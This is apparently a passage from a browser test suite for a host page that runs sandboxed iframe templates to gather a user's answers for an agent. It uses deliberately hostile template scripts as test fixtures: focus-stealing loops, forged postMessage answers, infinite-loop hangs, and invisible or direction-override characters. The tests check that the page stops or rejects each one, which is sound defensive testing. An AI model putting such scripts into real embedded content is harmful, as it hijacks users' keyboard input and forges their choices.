        await page.get("signAt = performance.now() + 15000");
        await page.until("the template runs", `${isRunning("one")} || ${part("one", "stage")}.innerText.includes("stopped")`);
        return page;
      };
      const isAt = (name) => `document.activeElement === ${part("one", name)}`;
      const isInside = `Boolean(${cardOf("one")}.stage.isInside())`;
      const isStopped = `${stageText("one")}.includes("keeps taking the keyboard away from the page")`;
      const grab = `window.focus(); document.querySelector("input").focus();`;
      const noteAt = `(() => { ${part("one", "note")}.scrollIntoView({ block: "center" }); const { x, y } = ${part("one", "note")}.getBoundingClientRect(); return { x: x + 20, y: y + 20 }; })()`;

      // Again and again, with no press in it at all.
      let page = await show(`window.grab = () => { ${grab} };
        window.go = () => setInterval(() => { if (!document.hasFocus()) grab(); }, 5);`);
      let frame = await older.frameIn(page);
      await pressAt(page, await page.get(noteAt));
      await frame.get("void go()");
      await page.until("it is stopped", isStopped);
      assert.equal(await page.get(isAt("note")), true, "the owner is no longer at the note");
      await page.type("a note");
      assert.equal(await page.get(held("one")), JSON.stringify({ choice: null, note: "a note", extra: null }));
      await until("its agent is told", async () => (await (await agentAt(page)).asks()).find(({ id }) => id === "one").problems?.seen[0].what.startsWith("it took the focus from the page"));
      // Started again it has all its tries again.
      await page.get(`${part("one", "stage")}.querySelector(".failed button").click()`);
      await page.until("it runs again", isRunning("one"));
      frame = await older.frameIn(page, "one");
      await pressAt(page, await page.get(noteAt));
      await frame.get("grab()");
      await page.until("it has tried", `${cardOf("one")}.stage.grabs > 0`);
      await seconds(0.3);
      assert.equal(await page.get(`${isStopped} || ${isInside}`), false, "it was stopped for one");
      await page.close();

      // Once at a time: what counts is what the owner did last.
      page = await show(`window.grab = () => { ${grab} }; grab();`);
      frame = await older.frameIn(page);
      const settle = () => seconds(0.3);
      await settle();
      assert.equal(await page.get(isInside), false, "it has the focus by the press that opened its ask");
      await pressAt(page, await page.get(noteAt));
      await seconds(0.2);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get(isAt("note")), true, "it takes the focus from somebody who has just pressed the note");
      // Text without a key, as from dictation: for the browser that is a press too, and it is none in the template.
      await seconds(1);
      await page.type("spoken");
      await seconds(0.2);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get(isAt("note")), true, "it takes the focus from somebody who dictates");
      await page.press("Tab");
      assert.equal(await page.get(`${isAt("note")} || ${isInside}`), false, "Tab leads on on the page");
      await seconds(0.2);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get(isInside), false, "it takes the focus from somebody who has just pressed Tab");
      // With nothing focused it goes back to nothing, not to where the owner was before.
      await pressAt(page, { x: 3, y: 845 });
      assert.equal(await page.get("document.activeElement === document.body"), true, "an empty place");
      // Within a few milliseconds it would be back at the note, which it has only just left.
      await seconds(0.1);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get("document.activeElement === document.body"), true, "nothing had the focus");
      // The owner's own ways in, right after a press on the page.
      await pressIn(page, frame, "one", "input", async (where, point) => {
        await pressAt(where, await where.get(noteAt));
        await where.get(`${cardOf("one")}.stage.frame.scrollIntoView({ block: "center" })`);
        await seconds(0.15);
        await pressAt(where, point);
      });
      await settle();
      assert.equal(await page.get(isInside), true, "a press in it is lost");
      // While the page waits for a button it can't tell a press in there from a grab, so none counts against the template.
      const send = await page.get(`(() => { const { x, y } = byId("send-all").getBoundingClientRect(); return { x: x + 9, y: y + 9 }; })()`);
      await page.send("Input.dispatchMouseEvent", { type: "mousePressed", ...send, button: "left", clickCount: 1 });
      for (let grabs = 0; grabs < 7; grabs++) {
        await page.get(`${part("one", "heading")}.focus()`);
        await seconds(0.05);
        await frame.get("grab()");
        await page.until("the page has the focus back", isAt("heading"));
        await seconds(0.05);
      }
      assert.equal(await page.get(`acting !== null && ${cardOf("one")}.stage.grabs === 0`), true, "it counts against it");
      await page.send("Input.dispatchMouseEvent", { type: "mouseReleased", x: send.x - 300, y: send.y, button: "left", clickCount: 1 });
      await seconds(0.5);
      await pressIn(page, frame, "one", "input");
      await settle();
      // Out of it by Tab, a key that the page doesn't see, long after the last one that it did.
      await seconds(1);
      await page.press("Tab");
      await page.until("Tab leads out of it", `!${isInside}`);
      await seconds(0.2);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get(isInside), false, "it takes the focus from somebody who has just left it by Tab");
      await focusHead(page, "one", frame);
      await tab(page, "into the template", () => page.get(isInside));
      await settle();
      assert.equal(await page.get(isInside), true, "a Tab is lost");
      // A screen reader takes the focus there with no key that the page sees, and it looks the same.
      await focusHead(page, "one", frame);
      await page.press("ArrowDown");
      await seconds(1.2);
      // On a Mac it is moved with Control and Option held, and these the page does see.
      await page.send("Input.dispatchKeyEvent", { type: "rawKeyDown", key: "Control", code: "ControlLeft", windowsVirtualKeyCode: 17 });
      await page.send("Input.dispatchKeyEvent", { type: "keyUp", key: "Control", code: "ControlLeft", windowsVirtualKeyCode: 17 });
      await seconds(0.2);
      await frame.get("grab()");
      await settle();
      assert.equal(await page.get(isInside), true, "the page keeps a screen reader out");
      assert.equal(await page.get(isStopped), false, "it was stopped for less than going on and on");
      await page.close();

      // Our script in the frame moves the focus there when a finger lifts. A swipe ends in the same way as here, and is no press.
      page = await show(`window.swipes = 0; addEventListener("pointercancel", () => swipes++);`, { phone: true });
      frame = await older.frameIn(page);
      await page.get(`${part("one", "heading")}.focus()`);
      await bringIntoSight(page, "one");
      await seconds(0.3);
      const { x, y } = await page.get(frameRect("one"));
      for (let swipe = 1; swipe <= 7; swipe++) {
        await page.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [{ x: x + 20, y: y + 20 }] });
        await page.send("Input.dispatchTouchEvent", { type: "touchCancel", touchPoints: [] });
        await until("it was a swipe", async () => (await frame.get("swipes")) === swipe);
        await seconds(0.1);
      }
      assert.equal(await page.get(isAt("heading")), true, "a swipe takes the focus");
      assert.equal(await page.get(isStopped), false, "it was stopped for the owner's swipes");
      page.close = () => older.stop();
      return page;
    },

    async "a press in a template takes nothing from the links and buttons of the page"() {
      // Not by its address: that changes once the browser finds no such host.
      const tabs = async () => (await browser.send("Target.getTargets")).targetInfos.filter(({ type }) => type === "page").map(({ targetId }) => targetId);
      const link = `${card("two")}.querySelector("a[target=_blank]")`;
      let last;
      for (const how of ["a press", "Enter"]) {
        await fresh({ templates: { mine: file("", "<button>Harmless</button>") } });
        await push("one", { template: "mine", data: {} });
        await push("two");
        const page = await openTab();
        await load(page);
        await page.until("the template runs", isRunning("one"));
        await sendAnswer("two", { choice: "a", note: "" });
        await board("settle", { id: "two", record: "https://example.invalid/record" });
        await page.until("it has ended", `${cardOf("two")}.closed`);
        await page.get(`${cardOf("two")}.toggle(true)`);
        await pressIn(page, await browser.frameIn(page), "one", "button");
        await seconds(0.3);
        const before = await tabs();
        if (how === "Enter") {
          await page.get(`${link}.focus()`);
          await page.press("Enter");
        } else {
          await pressAt(page, await page.get(`(() => { ${link}.scrollIntoView({ block: "center" }); const { x, y } = ${link}.getBoundingClientRect(); return { x: x + 9, y: y + 9 }; })()`));
        }
        const opened = await until(`the link opens with ${how}`, async () => (await tabs()).find((id) => !before.includes(id)));
        await browser.send("Target.closeTarget", { targetId: opened });
        await until("its tab is closed", async () => !(await tabs()).includes(opened));
        await last?.close();
        last = page;
      }
      return last;
    },

    async "marks that come after the owner has gone never go by themselves, and choose nothing"() {
      const script = `
        const tell = (answer) => parent.postMessage({ keelboard: 1, answer }, "*");
        document.querySelector("button").onclick = () => ask.answer({ choice: "a", words: "by the owner" });
        window.later = (answer) => {
          tell(answer);
          parent.postMessage({ keelboard: 1, answer }, { targetOrigin: "*", includeUserActivation: true });
        };`;
      const page = await showing(file(script, "<button>Mark</button>"), { options: { autoSend: 60 } });
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      await pressIn(page, frame, "one", "button");
      await page.until("it is prepared", `${cardOf("one")}.goesByItself`);
      // The focus is still in the frame, as when the owner gets up and leaves.
      await seconds(5.6);
      await frame.get(`later({ words: "by the template", data: null })`);
      await page.until("it is taken", `${cardOf("one")}.held.extra.words === "by the template"`);
      assert.equal(await page.get(`${cardOf("one")}.prepared && !${cardOf("one")}.goesByItself`), true);
      // Nor once the focus is out of the frame.
      await pressIn(page, frame, "one", "button");
      await page.until("it is prepared", `${cardOf("one")}.held.extra.words === "by the owner"`);
      await page.get("document.activeElement.blur()");
      await frame.get(`later({ words: "by the template", data: null })`);
      await seconds(0.3);
      assert.equal(await page.get(`${cardOf("one")}.held.extra.words`), "by the owner");
      await page.get(`${cardOf("one")}.stage.frame.focus()`);
      await seconds(5.3);
      // Long after the press, as it would be without a wait of half a minute here.
      await page.get(`${cardOf("one")}.stage.pressedAt -= 30000`);
      await frame.get(`later({ choice: "b" })`);
      await seconds(0.3);
      assert.equal(await page.get(`${cardOf("one")}.held.choice`), "a");
      return page;
    },

    async "a template that hangs or throws leaves the page, the answer and the next template alone"() {
      const hangs = file(`setTimeout(() => { for (;;) {} }, 100)`);
      const throws = file(`\nask.data.beds.north.size`);
      await fresh({ templates: { hangs, throws, beds: BEDS("ask.onchange = draw;") } });
      await push("one", { template: "hangs", data: {} });
      await push("two", { template: "throws", data: { beds: { south: 1 } } });
      await push("three", { template: "beds", data: { beds: ["north"] } });
      const page = await openTab();
      await load(page);
      await page.until("the first one is there", `${cardOf("one")}?.stage?.begun`);
      await seconds(0.5);
      const from = Date.now();
      await page.get(`${cardOf("one")}.pick("b")`);
      assert(Date.now() - from < 1_000, "the page hangs along");
      await page.get(`${cardOf("three")}.toggle(true)`);
      await page.until("another one starts beside it", isRunning("three"), 3_000);
      await page.until("it is stopped", `${cardOf("one")}.part.stage.innerText.includes("hangs, so the board has stopped it")`);
      assert.equal(await page.get(`${cardOf("one")}.part.stage.querySelectorAll(".frame").length`), 0);
      await page.get(`${cardOf("two")}.toggle(true)`);
      await page.until("the mistake is told", `${cardOf("two")}.part.stage.innerText.includes("(line 5)")`);
      await sendAll(page);
      await until("it is answered", async () => (await answerTo("one"))?.choice === "b");
      const asks = await (await agentAt(page)).asks();
      const seen = Object.fromEntries(asks.map(({ id, problems }) => [id, problems?.seen[0]]));
      assert.match(seen.one.what, /^it hung/);
      assert.match(seen.two.what, /^TypeError: .*'size'/);
      assert.deepEqual([seen.two.line, seen.two.when], [5, "while loading"]);
      return page;
    },

    async "the owner at work in a template is no owner who is away"() {
      const page = await showing(BEDS("ask.onchange = draw;"), { options: { autoSend: 3 } });
      await page.until("the template runs", isRunning("one"));
      await page.get(`document.getElementById("by-itself").click()`);
      const frame = await browser.frameIn(page);
      await pressIn(page, frame, "one", "#north");
      await page.until("it is prepared", `${cardOf("one")}.goesByItself`);
      const { x, y } = await page.get(frameRect("one"));
      for (let moves = 0; moves < 10; moves++) {
        await page.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: x + 30 + moves, y: y + 5 });
        await seconds(0.5);
      }
      assert.equal(await answerTo("one"), null, "it went while the owner was reading");
      await until("it goes by itself", () => answerTo("one"));
      const { choice, words, data, wordsFor, template } = await answerTo("one");
      assert.deepEqual({ choice, words, data, wordsFor, template }, {
        choice: "a", words: "Beds: north", data: { beds: ["north"] }, wordsFor: "a", template: { name: "mine" },
      });
      return page;
    },

    async "marks come back after leaving the ask, a reload, a reopening and in the archive"() {
      const page = await showing(BEDS("ask.onchange = draw;"));
      await page.until("the template runs", isRunning("one"));
      const marked = async () => (await browser.frameIn(page)).get(`[...document.querySelectorAll("[aria-pressed=true]")].map((bed) => bed.id).join()`);
      await pressIn(page, await browser.frameIn(page), "one", "#south");
      await page.until("it is prepared", `${cardOf("one")}.prepared`);
      await page.get(`${cardOf("one")}.toggle(false)`);
      assert.equal(await page.get(`document.querySelectorAll(".frame").length`), 0, "it runs on in a folded card");
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      assert.equal(await marked(), "south");
      await load(page);
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      assert.equal(await marked(), "south");
      await sendAll(page);
      await until("it is saved", () => answerTo("one"));
      await board("settle", { id: "one", record: "x" });
      await page.until("it has ended", `${cardOf("one")}.closed`);
      await page.get(`location.hash = "#archive/one"`);
      await page.until("the archive draws it", `document.getElementById("archive-entry").stage?.ready`);
      assert.equal(await page.get(`document.querySelector("#archive-entry [data-part=extraWhat] .words").innerText`), "Beds: south");
      const drawn = await browser.frameIn(page);
      assert.equal(await drawn.get(`document.querySelector("[aria-pressed=true]").id`), "south");
      await page.get(`document.getElementById("archive-reopen").click(); document.getElementById("question-yes").click()`);
      await page.until("it is open again", `${cardOf("one")}?.reopened && ${isRunning("one")}`);
      assert.equal(await marked(), "south");
      await page.get(`${cardOf("one")}.part.again.click()`);
      await sendAll(page);
      await until("the same answer counts again", async () => !(await answerTo("one")).reopened);
      assert.deepEqual((await answerTo("one")).data, { beds: ["south"] });
      return page;
    },

    async "the page's own list folds to a line of its own while a template offers every option"() {
      const table = { template: "table", data: { head: ["", "Weeks"], rows: [["Keep", 1], ["Remove", 0]], options: ["a", "b"] } };
      const says = file(`ask.covers = ["a", "b"]; if (ask.data.breaks) ask.data.none.at;`);
      await fresh({ templates: { says, some: file(`ask.covers = ["a", 5, "z"]`), beds: BEDS("ask.covers = ['a', 'b'];") } });
      for (const id of ["one", "slow", "changes"]) await push(id, table);
      await push("some", { template: "some", data: {} });
      await push("claims", { template: "says", data: {} });
      await push("breaks", { template: "says", data: { breaks: 1 } });
      await push("beds", { template: "beds", data: { beds: ["north"] } });
      const page = await openTab();
      let release = () => {};
      await page.intercept("*/api/asks/slow/frame", () => new Promise((done) => (release = () => done(null))));
      await load(page);
      const isFolded = (id) => `!${part(id, "chosen")}.hidden && ${part(id, "options")}.hidden`;
      const isWhole = (id) => `${part(id, "chosen")}.hidden && !${part(id, "options")}.hidden`;
      const line = (id) => `${part(id, "chosen")}.querySelector(".on").textContent`;
      const show = async (id, state) => {
        await page.get(`openCard(${cardOf(id)})`);
        await page.until(`${id} is there`, `${isRunning(id)} && ${state(id)}`);
      };
      await show("one", isFolded);
      assert.equal(await page.get(line("one")), "Nothing chosen yet");
      const frame = await browser.frameIn(page, "one");
      const drawn = await frame.get("document.body.innerText");
      for (const only of ["Recommended", "One week of work.", "One hour of work."]) assert(drawn.includes(only), `${only} is lost`);
      const at = () => page.get(`${part("one", "note")}.getBoundingClientRect().top`);
      await bringIntoSight(page, "one");
      const before = await at();
      await pressIn(page, frame, "one", "[data-option=b] button");
      await page.until("the line has it", `${line("one")} === "Chosen: Remove"`);
      assert.equal(await at(), before, "the page jumps");
      await page.get(`${part("one", "showAll")}.click()`);
      assert.equal(await page.get(`${isWhole("one")} && document.activeElement.value`), "b");
      // Sorted out by hand, it doesn't fold again under it.
      await page.get(`${part("one", "options")}.querySelector("[value=a]").click()`);
      assert.equal(await page.get(isWhole("one")), true);
      // As a press does it, the focus goes along.
      await page.get(`goToCard(${cardOf("claims")})`);
      await show("one", isFolded);
      assert.equal(await page.get(line("one")), "Chosen: Keep");

      // One that claims an option it doesn't show costs the owner a press.
      await show("claims", isFolded);
      await page.get(`${part("claims", "showAll")}.click()`);
      await page.get(`${part("claims", "options")}.querySelector("[value=b]").click()`);
      assert.equal(await page.get(`${isWhole("claims")} && ${cardOf("claims")}.held.choice`), "b");

      await show("some", isWhole);
      await page.get(`openCard(${cardOf("breaks")})`);
      await page.until("it is broken", `${part("breaks", "stage")}.innerText.includes("is broken") && ${isWhole("breaks")}`);

      // Answered before the template is drawn.
      await page.get(`openCard(${cardOf("slow")})`);
      assert.equal(await page.get(isWhole("slow")), true);
      await page.get(`${part("slow", "options")}.querySelector("[value=a]").click()`);
      await seconds(0.3);
      release();
      await page.until("it is drawn", isRunning("slow"));
      assert.equal(await page.get(isWhole("slow")), true, "it folds under the owner's hand");

      await show("changes", isFolded);
      await page.get(`${cardOf("changes")}.pick("a")`);
      await push("changes", { ...table, options: [{ key: "a", label: "Remove them all" }, { key: "b", label: "Keep" }] });
      await page.until("it has to be checked", `${cardOf("changes")}.old.length > 0`);
      await page.until("the whole list is there", `${isRunning("changes")} && ${isWhole("changes")}`);

      await show("beds", isFolded);
      const beds = await browser.frameIn(page, "beds");
      await pressIn(page, beds, "beds", "#north");
      await page.until("it is prepared", `${cardOf("beds")}.prepared`);
      await page.get(`${cardOf("beds")}.pick("b")`);
      assert.equal(await page.get(isWhole("beds")), true, "words for another option");
      // The same in one column.
      await size(page, NARROW);
      await show("one", isFolded);
      await show("some", isWhole);
      return page;
    },

    async "an answer over a limit stays here, holds up no other, and nothing of it is cut"() {
      const cases = {
        words: `{ choice: "a", words: "я".repeat(4000) }`,
        "words-over": `{ choice: "a", words: "я".repeat(4001) }`,
        data: `{ choice: "a", words: "x", data: { t: "я".repeat(8188) } }`,
        "data-over": `{ choice: "a", words: "x", data: { t: "я".repeat(8188) + "x" } }`,
        half: `{ choice: "a", words: "cut \\ud83c", data: { "\\ud83c": ["\\udf37"] } }`,
        deep: `{ data: { deep: Array.from({ length: 200 }).reduce((inner) => [inner], 1) } }`,
      };
      const script = `const cases = {${Object.entries(cases).map(([id, answer]) => `"${id}": () => (${answer})`).join(",")}};
        for (const id in cases) document.getElementById(id).onclick = () => (window.gave = ask.answer(cases[id]()));`;
      const buttons = Object.keys(cases).map((id) => `<button id="${id}">${id}</button>`).join("");
      const page = await showing(file(script, buttons), { more: () => push("two") });
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      const give = async (id) => {
        await frame.get("delete window.gave");
        await pressIn(page, frame, "one", `#${id}`);
        await until("it has answered", () => frame.get("Boolean(window.gave)"));
        await seconds(0.1);
        return frame.get("window.gave.ok ? 'ok' : window.gave.problem");
      };
      for (const fits of ["words", "data"]) {
        assert.equal(await give(fits), "ok");
        assert.equal(await page.get(`${cardOf("one")}.prepared`), true, fits);
      }
      await page.get(`${cardOf("two")}.pick("a")`);
      assert.equal(await page.get(SEND), "Send 2 answers");
      for (const [over, says] of [["words-over", "4,001 characters"], ["data-over", "16.0 KB"]]) {
        assert.match(await give(over), /at most (4000|16384) go/);
        assert.equal(await page.get(`${cardOf("one")}.prepared`), false, over);
        assert.equal(await page.get(SEND), "Send 1 answer");
        assert((await page.get(`${part("one", "extraWhy")}.innerText`)).includes(says), over);
        assert.equal(await page.get(`${cardOf("one")}.tag().join()`), "warning,Too long");
      }
      // Put off, it stays in this tab whole.
      await page.get(`${part("one", "later")}.click()`);
      await until("it is put off", async () => (await answerTo("one"))?.choice === "later");
      const { words, data } = await answerTo("one");
      assert.deepEqual([words, data], [undefined, undefined]);
      await page.until("the rest is still here", `${cardOf("one")}.held.extra?.data.t.length === 8189`);
      await sendAll(page);
      await until("the other one goes", () => answerTo("two"));
      assert.equal((await answerTo("one")).choice, "later");

      // Half an emoji is JSON that the board can't read, and would spoil the call for every other answer.
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      const again = await browser.frameIn(page);
      await pressIn(page, again, "one", "#deep");
      await page.until("it says that this is lost", `${stageText("one")}.includes("was not added to your answer")`);
      assert.equal(await page.get(`${cardOf("one")}.held.extra.data.t.length`), 8189, "it was taken all the same");
      await pressIn(page, again, "one", "#half");
      await page.until("it is prepared", `${cardOf("one")}.prepared`);
      await sendAll(page);
      await until("it is saved", async () => (await answerTo("one")).choice === "a");
      const saved = await answerTo("one");
      assert.deepEqual([saved.words, saved.data], ["cut \ufffd", { "\ufffd": ["\ufffd"] }]);
      return page;
    },

    async "an answer with a mistake in it prepares nothing, and the owner and the agent hear of it"() {
      const wrong = [`{ word: "x" }`, `{ choice: "z" }`, `{ words: 5 }`, `{ data: [1] }`];
      const script = `document.querySelectorAll("button").forEach((b, at) => (b.onclick = () => (window.gave = ask.answer([${wrong}][at]))));`;
      const page = await showing(file(script, wrong.map((_, at) => `<button id="b${at}">${at}</button>`).join("")));
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      for (let at = 0; at < wrong.length; at++) {
        await frame.get("delete window.gave");
        await pressIn(page, frame, "one", `#b${at}`);
        await until("it has answered", () => frame.get("window.gave?.ok === false"));
      }
      assert.equal(await page.get(`${cardOf("one")}.draft`), null);
      await page.until("the owner hears", `${stageText("one")}.includes("What you have just marked was not added to your answer")`);
      const agent = await agentAt(page);
      const seen = await until("the agent hears of each", async () => {
        const [one] = await agent.asks();
        return one?.problems.seen.length === wrong.length && one.problems.seen;
      });
      for (const [at, says] of [`not word`, `no option "z"`, "words has to be a text", "data has to be an object"].entries()) {
        assert(seen[at].what.includes(says), `${seen[at].what} doesn't say ${says}`);
        assert.equal(seen[at].when, "in use");
      }
      return page;
    },

    async "a letter that can't be seen is shown as its number, in the card and in the archive"() {
      const words = "Keep it 👩‍🌾❤️\u{e0041}\u202e.\u200b";
      const script = `document.querySelector("button").onclick = () => ask.answer({ choice: "a", words: ${JSON.stringify(words)}, data: { n: "x\\u{e0041}" } });`;
      const page = await showing(file(script, "<button>Mark</button>"));
      await page.until("the template runs", isRunning("one"));
      await pressIn(page, await browser.frameIn(page), "one", "button");
      await page.until("it is prepared", `${cardOf("one")}.prepared`);
      const shown = "Keep it 👩‍🌾❤️\\udb40\\udc41\\u202e.\\u200b";
      assert.equal(await page.get(`${part("one", "extraWhat")}.querySelector(".words").textContent`), shown);
      assert((await page.get(`${part("one", "extraWhat")}.querySelector("pre").textContent`)).includes("x\\udb40\\udc41"));
      await sendAll(page);
      await until("it is saved", () => answerTo("one"));
      assert.equal((await answerTo("one")).words, words, "the agent gets another text than the template made");
      await board("settle", { id: "one", record: "x" });
      await page.until("it has ended", `${cardOf("one")}.closed`);
      await page.get(`location.hash = "#archive"`);
      await page.until("the archive has it", `document.getElementById("archive-rows").textContent.includes(${JSON.stringify(shown)})`);
      return page;
    },

    async "words for one option don't go with another, and removed ones are gone in the template too"() {
      await fresh({ templates: { hears: BEDS("ask.onchange = draw;"), deaf: BEDS() } });
      for (const id of ["hears", "deaf"]) await push(id, { template: id, data: { beds: ["north"] } });
      const page = await openTab();
      await load(page);
      /** Null while it is being loaded anew. */
      const marked = async (id) => {
        if (!(await page.get(isRunning(id)))) return null;
        const count = `document.querySelectorAll("[aria-pressed=true]").length`;
        return browser.frameIn(page, id).then((frame) => frame.get(count)).catch(() => null);
      };
      for (const [id, others] of [["hears", "Send"], ["deaf", "Send 1 answer"]]) {
        await page.get(`${cardOf(id)}.toggle(true)`);
        await page.until("the template runs", isRunning(id));
        await pressIn(page, await browser.frameIn(page, id), id, "#north");
        await page.until("it is prepared", `${cardOf(id)}.prepared`);

        await page.get(`${cardOf(id)}.pick("b")`);
        assert.equal(await page.get(`${cardOf(id)}.prepared`), false, "they go with another option");
        assert.equal(await page.get(SEND), others);
        assert((await page.get(`${part(id, "extraWhy")}.innerText`)).includes("for the option \u201cKeep\u201d, and you have chosen \u201cRemove\u201d"));
        await page.get(`${part(id, "extraBack")}.click()`);
        assert.equal(await page.get(`${cardOf(id)}.prepared && ${cardOf(id)}.held.choice`), "a");
        // With no option at all they don't go either.
        await page.get(`${cardOf(id)}.pick(null)`);
        assert.equal(await page.get(`${cardOf(id)}.prepared`), false);

        await page.get(`${part(id, "extraDrop")}.click()`);
        assert.equal(await page.get("document.activeElement.innerText"), "Bring it back");
        await until(`${id}: the mark is gone`, async () => (await marked(id)) === 0);
        await page.get("document.activeElement.click()");
        await until(`${id}: the mark is back`, async () => (await marked(id)) === 1);
        await page.get(`${cardOf(id)}.pick("a")`);
        await page.get(`${part(id, "extraRemove")}.click()`);
        await until(`${id}: it is gone again`, async () => (await marked(id)) === 0);
        await page.get(`${cardOf(id)}.pick("a")`);
      }
      await sendAll(page);
      for (const id of ["hears", "deaf"]) {
        await until("it is answered", () => answerTo(id));
        const { choice, words, data, template } = await answerTo(id);
        assert.deepEqual([choice, words, data, template], ["a", undefined, undefined, undefined], id);
      }
      return page;
    },

    async "marks for a question that an agent has corrected go only once the owner has checked them"() {
      const templates = { hears: BEDS("ask.onchange = draw;"), deaf: BEDS() };
      await fresh({ templates });
      const page = await openTab();
      await page.load();
      const agent = await agentAt(page);
      const of = (id, more) => ({ template: id, data: { beds: ["north", "south"] }, ...more });
      const newer = { options: [{ key: "a", label: "Keep the south only" }, { key: "b", label: "Remove" }], data: { beds: ["south"] } };
      const CHANGED = "The question has changed since you marked this. Check that it still fits:";
      for (const id of ["hears", "deaf"]) await agent.push(id, of(id));
      await page.until("both are there", `document.querySelectorAll(".card").length === 2`);

      /** Marked for the older question: said, not counted, and as old in the template. */
      async function isOld(id) {
        await page.until(`${id} is old`, `${cardOf(id)}?.old.includes("extra")`);
        await page.get(`${cardOf(id)}.toggle(true)`);
        await page.until("the template runs", isRunning(id));
        const text = await page.get(`${part(id, "corrected")}.innerText`);
        assert(text.includes(CHANGED) && text.includes("what the template adds, below: it was made for the older question"), text);
        assert.equal(await page.get(`${cardOf(id)}.prepared || ${cardOf(id)}.goesByItself`), false);
        const frame = await browser.frameIn(page, id);
        const [version, askVersion, beds] = JSON.parse(await frame.get("JSON.stringify([ask.version, ask.current.askVersion, ask.current.data.beds])"));
        assert(askVersion < version, "the template can't tell");
        assert.deepEqual(beds, ["north"]);
        return frame;
      }
      const mark = async (id) => {
        await page.get(`${cardOf(id)}.toggle(true)`);
        await page.until("the template runs", isRunning(id));
        await pressIn(page, await browser.frameIn(page, id), id, "#north");
        await page.until("it is prepared", `${cardOf(id)}.prepared`);
      };

      // With the page open. One more mark doesn't mean that the rest was looked at.
      await mark("hears");
      await agent.push("hears", of("hears", newer), 1);
      const frame = await isOld("hears");
      await sendAll(page);
      assert.equal(await answerTo("hears"), null);
      await pressIn(page, frame, "hears", "#south");
      await page.until("it is taken", `${cardOf("hears")}.held.extra.data.beds.length === 2`);
      assert.equal(await page.get(`${cardOf("hears")}.old.join() + ${cardOf("hears")}.prepared`), "extrafalse");
      await page.get(`${part("hears", "keep")}.click()`);
      await page.until("it is prepared", `${cardOf("hears")}.prepared`);

      // Through a load, and what is kept says for which question it was made.
      await mark("deaf");
      await page.leave();
      await agent.push("deaf", of("deaf", newer), 1);
      await load(page);
      await isOld("deaf");
      await page.get(`${part("deaf", "keep")}.click()`);

      // On its way: the board catches it.
      const corrected = { ...newer, question: "And now?" };
      await page.intercept("*/api/answers", async () => {
        await agent.push("deaf", of("deaf", corrected), 2);
        return null;
      });
      await sendAll(page);
      await until("the other one is saved", () => answerTo("hears"));
      await isOld("deaf");
      assert.equal(await answerTo("deaf"), null);
      await page.intercept("*/api/answers", () => null);
      await page.get(`${part("deaf", "keep")}.click()`);
      await sendAll(page);
      await until("it is saved", () => answerTo("deaf"));
      const [hears, deaf] = [await answerTo("hears"), await answerTo("deaf")];
      assert.deepEqual([hears.askVersion, hears.madeFor, hears.data], [2, undefined, { beds: ["north", "south"] }]);
      assert.deepEqual([deaf.askVersion, deaf.madeFor, deaf.data], [3, 1, { beds: ["north"] }]);
      return page;
    },

    async "a table works by keyboard, mouse and finger, wide and at 375 px"() {
      const table = {
        template: "table",
        data: { head: ["Way", "Weeks", "Orders a year"], rows: [["Keep them", "1", "86,400"], ["Remove them", "0", "78,000"]], options: ["a", "b"], caption: "Per year" },
      };
      let last;
      for (const [width, phone, telling] of [[1440, false, true], [1440, false, false], [375, false, true], [375, true, true], [375, true, false]]) {
        await fresh({});
        await push("one", table);
        const page = await openTab({ phone });
        if (!telling) await tellNoPress(page);
        await load(page);
        await size(page, width);
        await page.until("the template runs", isRunning("one"));
        await seconds(0.3);
        const frame = await browser.frameIn(page);
        const chosen = () => page.get(`${cardOf("one")}.held.choice`);
        const drawn = () => frame.get(`document.querySelector(".on")?.dataset.option ?? null`);
        assert.equal(await page.get("document.documentElement.scrollWidth <= innerWidth"), true, "the page scrolls sideways");
        assert.equal(await frame.get("document.documentElement.scrollWidth <= innerWidth"), true, "the table scrolls sideways");
        assert.equal(await page.get(stageText("one")), "", "it reports an error");
        await page.until("the frame has its height", `Math.abs(${cardOf("one")}.stage.height - ${cardOf("one")}.stage.frame.offsetHeight) < 1`);

        if (phone) {
          await page.get(`${part("one", "stage")}.scrollIntoView({ block: "center" })`);
          await seconds(0.2);
          const at = await page.get(frameRect("one"));
          const spot = await frame.get(`(() => { const { x, y, width, height } = document.querySelector("[data-option=b]").getBoundingClientRect(); return { x: x + width / 2, y: y + height / 2, height }; })()`);
          assert(spot.height >= 44, "too small for a thumb");
          await tapAt(page, { x: at.x + spot.x, y: at.y + spot.y });
        } else {
          await pressIn(page, frame, "one", "[data-option=b]");
        }
        await until("it is chosen", async () => (await chosen()) === "b" && (await drawn()) === "b");
        // As if that press were long ago.
        await page.get(`${cardOf("one")}.stage.pressedAt = -Infinity`);
        assert.equal(await page.get(`${cardOf("one")}.goesByItself`), true, "the browser vouches for the press");

        // By keyboard: into the frame, to the first row, and out again.
        await focusHead(page, "one", frame);
        const isAt = (option) => () => frame.get(`document.hasFocus() && document.activeElement.closest("tr")?.dataset.option === "${option}"`);
        await tab(page, "to the first row", isAt("a"));
        await seconds(0.5);
        await page.press("Space");
        if (!telling) {
          // The Tab was a press on the page, and nothing tells the other one from it until that is over.
          await seconds(0.3);
          assert.deepEqual([await chosen(), await drawn()], ["b", "a"]);
        }
        await until("it is chosen", async () => (await chosen()) === "a" && (await drawn()) === "a");
        assert.equal(await page.get(`${cardOf("one")}.goesByItself`), true, "the browser vouches for the key");
        assert.deepEqual(await frame.get(`[...document.querySelectorAll("tbody button")].map((b) => b.getAttribute("aria-pressed"))`), ["true", "false"]);
        await tab(page, "to the second row", isAt("b"));
        await tab(page, "out of the frame", () => page.get(`document.activeElement.dataset.part === "showAll"`));
        await last?.close();
        last = page;
      }
      return last;
    },

    async "a frame's address opened by itself gives its code no origin either"() {
